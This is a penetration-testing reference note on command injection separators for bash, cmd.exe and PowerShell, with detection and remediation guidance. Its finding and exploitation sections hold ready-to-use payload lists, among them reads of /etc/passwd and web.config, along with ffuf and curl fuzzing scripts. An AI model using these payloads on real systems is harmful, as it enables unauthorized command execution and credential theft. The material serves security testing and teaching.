# Command Injection Separators

The characters that end one command and begin another — `;`, `&`, `&&`, `|`, `||`, newline, `` ` ` `` and `$( )` — together with the probe sets that identify which of them your target's shell actually honours.

> [!warning] Authorized use only
> Every probe below executes a command on somebody else's server. Even `id` is unauthorised computer access without written permission. Use these only against systems you own or have explicit written authorisation to test, keep the commands non-destructive, and record everything you send.

---

## Overview

An application builds a command string by concatenation, hands it to a shell, and the shell parses it. Parsing is the whole vulnerability: the shell does not know which bytes came from the developer and which came from the request, so a metacharacter supplied by the attacker is treated as **syntax** rather than as **data**.

```php
<?php
// The developer's intent: one command, one argument.
$host = $_GET['host'];
system("ping -c 1 " . $host);
```

With `host=127.0.0.1` the shell sees one command. With `host=127.0.0.1;id` it sees two, separated by a control operator, and runs both.

The separator you need depends on three things:

| Question | Why it changes the answer |
|---|---|
| Which shell? | `sh`/`bash` and `cmd.exe` share `&`, `&&`, `\|`, `\|\|` but differ on `;`, `` ` ` `` and `$( )`. |
| Where does my input land? | At the end of the command line, or in the middle with more arguments after it? |
| Is my input inside quotes? | Inside `'...'` or `"..."` a separator is just a character until you close the quote. |

This note answers the first question by testing all of them. Once a separator works, [[Command-Injection-Filter-Bypass]] handles the case where the *command* you want to run is blocked, and [[Blind-Command-Injection-Payloads]] handles the case where you cannot see the output.

---

## How It Works

### The POSIX control operators

The Shell Command Language defines a fixed set of **control operators** — tokens that terminate a command and determine what happens next. Everything in the probe set below is one of them, or an expansion that runs a command as a side effect.

| Operator | Name | Semantics |
|---|---|---|
| `;` | Sequential list | Run the left command, wait, then run the right one unconditionally. |
| `<newline>` | List terminator | Identical to `;`. A literal `\n` byte ends a command. |
| `&` | Asynchronous list | Run the left command in the background, immediately run the right one. |
| `&&` | AND list | Run the right command **only if** the left one exited `0`. |
| `\|\|` | OR list | Run the right command **only if** the left one exited non-zero. |
| `\|` | Pipeline | Run both, connecting the left command's stdout to the right command's stdin. |
| `(` `)` | Subshell | Group commands into a child shell. Used to close a subshell the app opened. |

Verified locally on GNU bash 5.3.9:

```bash
$ bash -c 'false || echo ran-after-or'
ran-after-or
$ bash -c 'false && echo not-shown; echo done'
done
```

That asymmetry is the practical reason `||` and `|` are the highest-value separators during testing: **they fire even when your injection has broken the original command**. If your input corrupts `ping -c 1 <host>` so that `ping` exits non-zero, `&&` and `;`-with-a-broken-prefix behave unpredictably, but `|| id` still runs and `| id` still runs because the pipeline's right-hand side is started regardless of the left-hand side's fate.

### Command substitution is not a separator

`` `cmd` `` and `$(cmd)` are **expansions**, not control operators. The shell runs the inner command during word expansion — *before* the outer command is executed at all — and substitutes its standard output into the command line.

```bash
$ bash -c 'echo "user is $(id -un)"'
user is labuser
```

Two consequences that matter in the field:

1. Substitution fires even where a separator would be syntactically illegal, for example inside a double-quoted argument: `ping -c 1 "$(id)"` runs `id` even though the value stays inside the quotes.
2. Single quotes suppress it entirely. Inside `'...'` neither `` ` ` `` nor `$( )` expands, which is exactly why `escapeshellarg()` in PHP wraps its argument in single quotes.

`$(...)` nests cleanly and is the modern form; backticks are POSIX-portable but nest badly and are mangled by more filters. Test both — a filter written against `$(` frequently forgets the backtick.

### Quoting context

Before any separator can work, your input must be *outside* a quoted string. The bare quote probes exist to detect this:

```php
<?php
// Input lands inside double quotes.
system("ls -l \"" . $_GET['dir'] . "\"");
```

Here `foo;id` runs nothing — the shell sees `ls -l "foo;id"`. `foo";id;"` does work, because the first `"` closes the developer's quote, `;id;` is parsed as syntax, and the trailing `"` re-opens a quote so the developer's closing `"` still has a partner. That is the entire purpose of the `'`, `'"`, `"`, `"'` entries in the probe set.

### Windows: `cmd.exe`

Microsoft's `cmd` reference documents the conditional processing symbols directly: `|` pipes output to the next command, `||` executes the next command **only if the previous one fails**, `&` groups or nests multiple commands, and `&&` runs the following command **only if the preceding command completes successfully**. It also states that `&`, `|` and `( )` are special characters that must be escaped with `^` or quoted when passed as arguments.

The differences that catch people out:

- **`;` is not a command separator in `cmd.exe`.** It is a token delimiter inside argument parsing — `dir a;b` is not two commands. A payload set that only carries `;` will produce a clean false negative on a Windows target.
- **`` ` ` `` and `$( )` do nothing.** There is no command substitution in `cmd.exe`. Use `&` chains, or `for /f` if you need a value inline.
- **`^` is the escape character**, so `^&` is a literal ampersand — and, usefully in reverse, `wh^oami` is still `whoami` (see [[Command-Injection-Filter-Bypass]]).
- **CRLF, not LF.** A bare `%0a` may or may not terminate a line depending on how the string is handed to `cmd`; `%0d%0a` is the safer encoded newline.

### Windows: PowerShell

PowerShell is a third grammar again, and increasingly the shell behind .NET and cross-platform Windows applications.

- `;` **is** a statement separator, unlike `cmd.exe`.
- `|` is the object pipeline, which still chains commands.
- `&&` and `||` are the *pipeline chain operators*. Microsoft's `about_Pipeline_Chain_Operators` documentation is explicit: "Beginning in PowerShell 7, PowerShell implements the `&&` and `||` operators to conditionally chain pipelines." On Windows PowerShell 5.1 — still the version shipped in-box on Windows Server — `&&` is a parse error, so a target that rejects `&&` but accepts `;` is a useful version tell.
- `$( )` is the subexpression operator and does substitute a command's output, so it behaves like the Unix form.
- `&` is the **call operator**, not a background operator: `& 'C:\path\prog.exe'` invokes a program. Backgrounding is `Start-Job` or a trailing `&` only in PowerShell 6+.

| Construct | `sh`/`bash` | `cmd.exe` | PowerShell 5.1 | PowerShell 7+ |
|---|---|---|---|---|
| `;` | Sequential | Not a separator | Statement separator | Statement separator |
| `&` | Background | Sequential | Call operator | Call operator / background |
| `&&` | AND list | AND list | Parse error | AND list |
| `\|\|` | OR list | OR list | Parse error | OR list |
| `\|` | Pipeline | Pipeline | Object pipeline | Object pipeline |
| `` `cmd` `` | Substitution | Literal | Backtick is the escape char | Backtick is the escape char |
| `$(cmd)` | Substitution | Literal | Subexpression | Subexpression |
| Newline | Terminator | Terminator (CRLF) | Terminator | Terminator |

---

## Finding It

### The bare metacharacter probe set

The minimal set. Send each one on its own, appended to a value the application already accepts, and watch for **any** change — different output, a stack trace, a delay, a truncated page, a changed `Content-Length`. Applies to both platforms; the shell quotes and CRLF forms matter most on Windows targets.

```bash
`
||
|
;
'
'"
"
"'
&
&&
%0a
%0a%0d
\r
\r\n
```

The quote combinations (`'`, `'"`, `"`, `"'`) are testing a different thing from the separators: whether your input sits *inside* a quoted argument in the original command. If it does, you must close the quote before any separator will be parsed as syntax.

### Transport encoding

Getting the byte to the shell intact is a separate problem from the shell parsing it:

- `&` **must** be `%26` in a query string or form body, or the web server splits it into a new parameter and the shell never sees it.
- `#` must be `%23`, or everything after it is treated as a fragment and never leaves the browser.
- `+` decodes to a space in `application/x-www-form-urlencoded`. Use `%2B` for a literal plus.
- `;` is usually safe raw, but encode as `%3B` if a front-end proxy or framework mangles it (some treat `;` as a legacy parameter separator).
- In JSON bodies, send the raw character — do not URL-encode. In XML, `&` must be `&amp;`.

### Newline injection

A newline is a command terminator to every Unix shell and is frequently missed by filters that carefully block `;`, `|` and `&`. `\n` is the literal two-character sequence, useful where the application unescapes it before use (a JSON string, a config value, a log format); `%0A` is the URL-encoded real newline byte.

```bash
\n/bin/ls -al\n
\n/usr/bin/id\n
\nid\n
\n/usr/bin/id;
\nid;
\n/usr/bin/id|
\nid|
;/usr/bin/id\n
;id\n
|usr/bin/id\n
|nid\n
\nid|
\nid;
\nid\n
\n/usr/bin/id\n
\n
```

URL-encoded forms, for query strings and form bodies:

```bash
%0Acat%20/etc/passwd
%0A/usr/bin/id
%0Aid
%0A/usr/bin/id%0A
%0Aid%0A
%0Aid
%0a id %0a
%0Aid%0A
%0A/usr/bin/id
%0A/usr/bin/id%0A
```

Newline is also the separator most likely to survive a validation regex, because `.` does not match `\n` by default in PCRE, Python `re`, and JavaScript. A pattern such as `^[a-zA-Z0-9.]+$` in PHP is bypassed by a trailing newline because PHP's `$` matches before a final newline unless the `D` modifier is set — a real and very common bug worth checking in any source you are given.

### Argument-terminator prefixes

When your input lands in the *middle* of a command line rather than at the end, you need to terminate the current argument first. The leading `a` stands in for any accepted value, and `a)` closes a parenthesis if the original command wraps your input in a subshell.

```bash
a);id
a;id
a);id;
a;id;
a);id|
a;id|
a)|id
a|id
a)|id;
a|id
a);/usr/bin/id
a;/usr/bin/id
a);/usr/bin/id;
a;/usr/bin/id;
a);/usr/bin/id|
a;/usr/bin/id|
a)|/usr/bin/id
a|/usr/bin/id
a)|/usr/bin/id;
a|/usr/bin/id
a|id|
a;id|
a;id;
a;id\n
```

Directory listing with the same prefix pattern:

```bash
|/bin/ls -al
```

### Driving the list with `ffuf`

`ffuf` 1.5.0-dev is installed on this machine. Put the probe set in a file and fuzz the parameter, sorting on response size and duration rather than status code — a command injection rarely changes the status.

```bash
# One separator per line in seps.txt
ffuf -u 'http://target.lab/ping.php?host=127.0.0.1FUZZ' \
     -w seps.txt \
     -mc all \
     -of csv -o seps-results.csv
```

```bash
# Same idea against a POST body, filtering out the baseline response size.
ffuf -u 'http://target.lab/ping.php' \
     -X POST -d 'host=127.0.0.1FUZZ' \
     -H 'Content-Type: application/x-www-form-urlencoded' \
     -w seps.txt -mc all -fs 1274
```

> [!tip]
> Anything that changes the response *at all* is worth a second look, including an error. `sh: 1: Syntax error: unexpected end of file` in a response body is proof that your bytes reached a shell parser — arguably a stronger signal than a successful `id`, because it names the shell.

---

## Exploitation

### In-band confirmation with `id`

`id` is the correct first command on Unix: short, present on every system, no side effects, and it prints something no application would ever emit. `whoami` is the Windows equivalent. Every combination of separator and path form is below because different filters block different ones.

```bash
;id;
;id
;id;
|id
|/usr/bin/id
|id|
|/usr/bin/id|
||/usr/bin/id|
|id;
||/usr/bin/id;
;id|
;|/usr/bin/id|
`id`
`/usr/bin/id`
| id
& id
; id
%0a id %0a
`id`
$;/usr/bin/id
|/usr/bin/id
;|/usr/bin/id|
;/usr/bin/id|
$;/usr/bin/id
;id|
;id;
`id`
|id
| id
;id
& id
&&id
```

The absolute-path variants (`/usr/bin/id`) matter when `PATH` is not set for the process the injection lands in — a common situation in `cron`, `systemd` units and some CGI environments. Note that `id` is `/usr/bin/id` on modern merged-`/usr` distributions and `/bin/id` on older ones; if one fails, try the other before concluding the separator does not work.

Two more with a path prefix, for when the injection point is a filename or a URL path:

```bash
/index.html|id|
/index.html|id|
```

And a network-state probe, useful because its output is long and unmistakable even in a truncated response:

```bash
;netstat -a;
```

### A complete exchange

Baseline — the application behaving normally:

```http
GET /ping.php?host=127.0.0.1 HTTP/1.1
Host: target.lab
Accept: */*
```

```http
HTTP/1.1 200 OK
Content-Type: text/html; charset=UTF-8
Content-Length: 137

<pre>PING 127.0.0.1 (127.0.0.1) 56(84) bytes of data.
64 bytes from 127.0.0.1: icmp_seq=1 ttl=64 time=0.031 ms
</pre>
```

Injection with `;` — note `%3B` so no intermediary mangles it:

```http
GET /ping.php?host=127.0.0.1%3Bid HTTP/1.1
Host: target.lab
Accept: */*
```

```http
HTTP/1.1 200 OK
Content-Type: text/html; charset=UTF-8
Content-Length: 189

<pre>PING 127.0.0.1 (127.0.0.1) 56(84) bytes of data.
64 bytes from 127.0.0.1: icmp_seq=1 ttl=64 time=0.031 ms
uid=33(www-data) gid=33(www-data) groups=33(www-data)
</pre>
```

Same thing when the original command is broken — `|` still delivers, because the pipeline's right-hand side runs regardless:

```http
GET /ping.php?host=%7Cid HTTP/1.1
Host: target.lab
Accept: */*
```

```http
HTTP/1.1 200 OK
Content-Type: text/html; charset=UTF-8
Content-Length: 55

<pre>uid=33(www-data) gid=33(www-data) groups=33(www-data)
</pre>
```

With `curl`, which is installed here:

```bash
# --get plus --data-urlencode does the encoding for you, which avoids
# the classic mistake of letting a bare & split the parameter.
curl -sS --get 'http://target.lab/ping.php' --data-urlencode 'host=127.0.0.1;id'
```

```bash
# Compare a baseline against each separator and print only the ones that differ.
base=$(curl -sS --get 'http://target.lab/ping.php' --data-urlencode 'host=127.0.0.1' | wc -c)
while IFS= read -r sep; do
  n=$(curl -sS --get 'http://target.lab/ping.php' \
        --data-urlencode "host=127.0.0.1${sep}id" | wc -c)
  [ "$n" != "$base" ] && printf '%s -> %s bytes\n' "$sep" "$n"
done < seps.txt
```

### Closing a quote first

When the probe results say your input is inside quotes, prefix every payload with the quote that closes it. These are the `whoami` forms, but the same prefixes apply to any command:

```bash
' whoami
' || whoami
' & whoami
' && whoami
'; whoami
" whoami
" || whoami
" | whoami
" & whoami
" && whoami
"; whoami
```

### Windows separators in practice

`;` is absent from this set on purpose — it does not separate commands in `cmd.exe`.

```bash
& whoami
&& whoami
| whoami
|| whoami
%26 whoami
%0d%0a whoami
```

```http
GET /lookup.aspx?name=server01%26whoami HTTP/1.1
Host: target.lab
```

```http
HTTP/1.1 200 OK
Content-Type: text/html; charset=utf-8
Content-Length: 62

<pre>server01
nt authority\network service
</pre>
```

PowerShell targets accept `;` and `$( )`, and `&&` only from version 7:

```powershell
; whoami
; $(whoami)
&& whoami          # PowerShell 7+ only; parse error on Windows PowerShell 5.1
| Out-String; whoami
$(Get-Content C:\inetpub\wwwroot\web.config)
```

### Escalating from a working separator

Reachability → confirmation → enumeration → persistence, in that order. Do not jump to a reverse shell: a single `id` in the response is already a critical finding, it is far easier to write up, and it is far less likely to break the target or trip incident response. Once the separator is known, [[Command-Injection-Payload]] carries the enumeration, webshell and shell payloads that use it.

---

## Impact

| Aspect | Detail |
|---|---|
| Direct result | Arbitrary command execution as the application's OS user. |
| Typical account | `www-data`, `apache`, `nginx`, `nobody` on Unix; `IIS APPPOOL\<pool>` or `NT AUTHORITY\NETWORK SERVICE` on Windows. |
| Confidentiality | Full read of everything the app user can read — `.env`, `web.config`, database credentials, private keys, session stores. |
| Integrity | Writes anywhere the app user can write, including the document root (webshell) and the application's own source. |
| Availability | Trivially fatal: `kill`, filling a disk, or a long `sleep` in every worker process. |
| Escalation | Local privilege escalation from an interactive shell; lateral movement using credentials found on disk. |
| CWE | [CWE-78](https://cwe.mitre.org/data/definitions/78.html) — Improper Neutralization of Special Elements used in an OS Command. |
| Severity | Critical in almost every context. A confirmed `id` is normally enough to demonstrate it; further exploitation is a scoping decision, not a proof requirement. |

---

## Detection

- **Shell control operators in parameter values.** `;`, `|`, `||`, `&`, `&&`, `` ` ``, `$(`, `%0a`, `%0d%0a` arriving in a hostname, filename, e-mail address, ID or sort field. Log the raw, pre-decode parameter value on every route that shells out; a hostname field containing a pipe has no legitimate explanation.
- **Quote-probe patterns.** A short burst of requests to the same parameter with the values `'`, `'"`, `"`, `"'` and nothing else is a signature of exactly this methodology and of nothing else.
- **Shell syntax errors in application logs.** `sh: 1: Syntax error: unexpected end of file`, `Unmatched "` or `The syntax of the command is incorrect.` written to stderr by a web worker means a shell parsed attacker-controlled input. Treat any occurrence as a confirmed injection point even if the attack failed.
- **Process-tree anomalies — the highest-fidelity signal available.** `httpd`, `nginx`, `php-fpm`, `node`, `w3wp.exe` spawning `sh`, `bash`, `cmd.exe`, `powershell.exe` or `id`/`whoami` is almost never legitimate. Instrument with `auditd` (`execve`), Sysmon Event ID 1, or EDR, and alert on the parent-process name.
- **`whoami` and `id` in HTTP.** The literal strings `id`, `whoami`, `uname`, `net user`, `systeminfo` inside a URL or body. Near-zero false positives outside a security tool.
- **Newline bytes where a newline cannot belong.** `%0a` or `%0d%0a` in a single-line field. Also catch the *decoded* form after the framework has parsed it, since a double-decode can reintroduce it.
- **Response-size clustering.** The comparison loop above sends the same parameter many times with tiny variations; alerting on N requests to one endpoint with a Levenshtein-similar parameter value catches the enumeration phase before the successful payload.

---

## Remediation

The class is fixed by making sure user data never becomes shell syntax. In priority order:

1. **Do not invoke a shell.** Almost every real case exists because a developer reached for `system()` when a library call would do — resolve a name with the DNS library rather than running `nslookup`, resize an image with a binding rather than running `convert`, check reachability with a raw socket rather than running `ping`. If there is no shell, there is no separator.
2. **When you must run a program, pass arguments as an array.** `execve`-family APIs hand each argument to the kernel individually with no shell in between, so `;`, `|` and `` ` `` become ordinary bytes in an argument:
   ```python
   # Safe: no shell, arguments passed as a list.
   subprocess.run(["ping", "-c", "1", host], shell=False, timeout=5, check=False)
   ```
   ```javascript
   // Safe: execFile does not spawn a shell. child_process.exec does.
   execFile("ping", ["-c", "1", host], { timeout: 5000 }, cb);
   ```
   ```java
   // Safe: the String[] overload of exec does not go through a shell.
   new ProcessBuilder("ping", "-c", "1", host).start();
   ```
3. **Never set `shell=True`, and never build a string for `system()`, `popen()`, `exec()`, `passthru()` or backticks from request data.** Grep the codebase for those five sinks and triage every hit; they account for essentially all real-world command injection.
4. **Validate positively against an allowlist, not negatively against a metacharacter blocklist.** A hostname matches `^[A-Za-z0-9]([A-Za-z0-9-]{0,61}[A-Za-z0-9])?(\.[A-Za-z0-9]([A-Za-z0-9-]{0,61}[A-Za-z0-9])?)*$`; a mode is one of three literal strings; a file is one of a known set. Blocklisting is what [[Command-Injection-Filter-Bypass]] exists to defeat.
5. **Anchor regexes correctly.** In PHP use the `D` modifier so `$` does not match before a trailing newline (`preg_match('/^[a-z0-9.]+$/D', $host)`); in Python use `re.fullmatch()` rather than `re.match()`; in Ruby use `\A` and `\z` rather than `^` and `$`. A large fraction of "we validate that" defences fall to a single appended `%0a`.
6. **Do not rely on `escapeshellarg()` alone.** It quotes the argument correctly, but it does not stop a command from interpreting its own options — an argument beginning with `-` can still change the invoked program's behaviour. Combine it with an allowlist and a `--` option terminator where the program supports one.
7. **Run the application unprivileged, in a container with a read-only filesystem, no compilers and no `nc`/`curl`/`wget`.** This does not prevent the injection but it caps the outcome.
8. **Instrument the process tree.** Alerting on unexpected child processes of the web server is the control that catches what prevention missed — cheap, high-fidelity, and independent of how the payload was encoded.

---

## References

- The Open Group Base Specifications — Shell Command Language, lists and control operators — <https://pubs.opengroup.org/onlinepubs/9799919799/utilities/V3_chap02.html>
- GNU Bash Reference Manual — Lists of Commands — <https://www.gnu.org/software/bash/manual/bash.html#Lists>
- Microsoft Learn — `cmd` command reference, conditional processing symbols — <https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/cmd>
- Microsoft Learn — `about_Pipeline_Chain_Operators` ("Beginning in PowerShell 7…") — <https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.core/about/about_pipeline_chain_operators>
- PortSwigger Web Security Academy — OS command injection — <https://portswigger.net/web-security/os-command-injection>
- OWASP Web Security Testing Guide — Testing for Command Injection (WSTG-INPV-12) — <https://owasp.org/www-project-web-security-testing-guide/>
- OWASP OS Command Injection Defense Cheat Sheet — <https://cheatsheetseries.owasp.org/cheatsheets/OS_Command_Injection_Defense_Cheat_Sheet.html>
- CWE-78 — <https://cwe.mitre.org/data/definitions/78.html>
- PHP Manual — `escapeshellarg()` and its caveats — <https://www.php.net/manual/en/function.escapeshellarg.php>

---

## Related
- [[Command-Injection-Payload]] — the payload hub this note was split out of, and the enumeration and shell payloads that use these separators.
- [[Command-Injection-Filter-Bypass]] — what to do when the separator works but the command name is blocked.
- [[Blind-Command-Injection-Payloads]] — confirming a separator when no output is returned.
- [[OS-Command-Injection]] — the vulnerability itself, vulnerable code and the PHP sink reference.
- [[OS-Command-Injection-Example]] — eight annotated vulnerable PHP scripts to practise these separators against.
- [[Generic-Payloads]] — the broader metacharacter seed list used to locate any injection point.
- [[Code-Injection]] — the adjacent class where the sink evaluates code rather than commands.
